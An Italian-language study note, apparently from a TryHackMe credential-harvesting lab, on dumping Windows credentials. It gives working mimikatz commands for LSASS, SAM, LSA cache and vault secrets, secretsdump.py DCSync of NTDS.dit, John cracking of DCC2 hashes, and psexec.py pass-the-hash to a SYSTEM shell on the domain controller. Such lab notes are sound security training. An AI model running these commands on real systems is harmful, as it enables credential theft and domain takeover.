# Credential Harvesting — mimikatz & secretsdump

> Da THM "Intro to Credential Harvesting" (completa).

**Dove Windows conserva le credenziali:**

| Store | Contenuto | Tool |
|-------|-----------|------|
| LSASS memory | NTLM hash, ticket Kerberos, a volte cleartext (sessioni attive) | mimikatz `sekurlsa` |
| SAM + SYSTEM | hash account **locali** | mimikatz `lsadump::sam` |
| LSA Secrets / cache | credenziali dominio cached (DCC2), password servizi/scheduled task | mimikatz `lsadump::cache`, secretsdump.py |
| DPAPI Vault | password salvate (RDP, browser, WiFi) | mimikatz `vault::` |
| NTDS.dit (DC) | hash di **tutto** il dominio | secretsdump.py `-just-dc` (DCSync) |

## 1. mimikatz (sul target, da Administrator, Defender off)

### Credential Vault (credenziali web/salvate)
```
mimikatz # vault::list            :: elenca credenziali nel vault
mimikatz # vault::cred /export    :: esporta tutto
```
⚠️ I segreti dei service account sono DPAPI-legati al loro contesto: servono token/password di quell'account.

### SAM + SYSTEM (hash locali)
```powershell
:: Copia degli hive (PowerShell admin)
reg save HKLM\SAM C:\Users\Administrator\Desktop\SAM
reg save HKLM\SYSTEM C:\Users\Administrator\Desktop\SYSTEM
```
```
mimikatz # lsadump::sam /sam:"C:\...\SAM" /system:"C:\...\SYSTEM"
```

### LSASS (sessioni attive)
```
mimikatz # privilege::debug          :: SeDebugPrivilege (obbligatorio)
mimikatz # sekurlsa::logonpasswords  :: dump credenziali in memoria
```
Gli utenti di dominio **senza sessione attiva** non compaiono.

### LSA Cache (DCC2 — logon offline di dominio)
```
mimikatz # privilege::debug
mimikatz # token::elevate    :: ruba il token SYSTEM
mimikatz # lsadump::cache    :: hash MsCacheV2/DCC2
```

## 2. secretsdump.py — dump remoto via DCE/RPC (da Linux)

Niente upload di binari: usa i meccanismi nativi Windows (RemoteRegistry, DRSUAPI).

```bash
# Con admin LOCALE: SAM + LSA secrets + cached domain creds (DCC2)
secretsdump.py WRK/Administrator:'password'@TARGET_IP -output local_dump
```
Output: SAM locali (`user:rid:LM:NT:::`) + cache dominio `$DCC2$10240#user#hash`.
⚠️ **DCC2 non è usabile per Pass-the-Hash** → solo crack offline (è lento, salted con username).

```bash
# Crack DCC2 con John (mscash2)
john --format=mscash2 dc2_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# (equivalente hashcat: -m 2100)
```

```bash
# Con DOMAIN ADMIN: DCSync del NTDS.dit (hash NTLM di TUTTI gli utenti + krbtgt)
secretsdump.py DOMINIO/utente:'password'@DC_IP -just-dc -output dc_dump
```
`-just-dc` = solo DRSUAPI (DCSync), salta SAM/LSA locali. Include l'hash di **krbtgt** → Golden Ticket.

## 3. Riuso → dominio completo

```bash
# Pass-the-Hash con l'NTLM di Administrator → shell SYSTEM sul DC
psexec.py 'DOMINIO/Administrator@DC_IP' -hashes :NT_HASH
```
Catena tipica: credenziali locali → dump cache DCC2 → crack → Domain Admin → DCSync → PtH → `nt authority\system` sul DC. **Nessun exploit, solo credenziali riusate.**
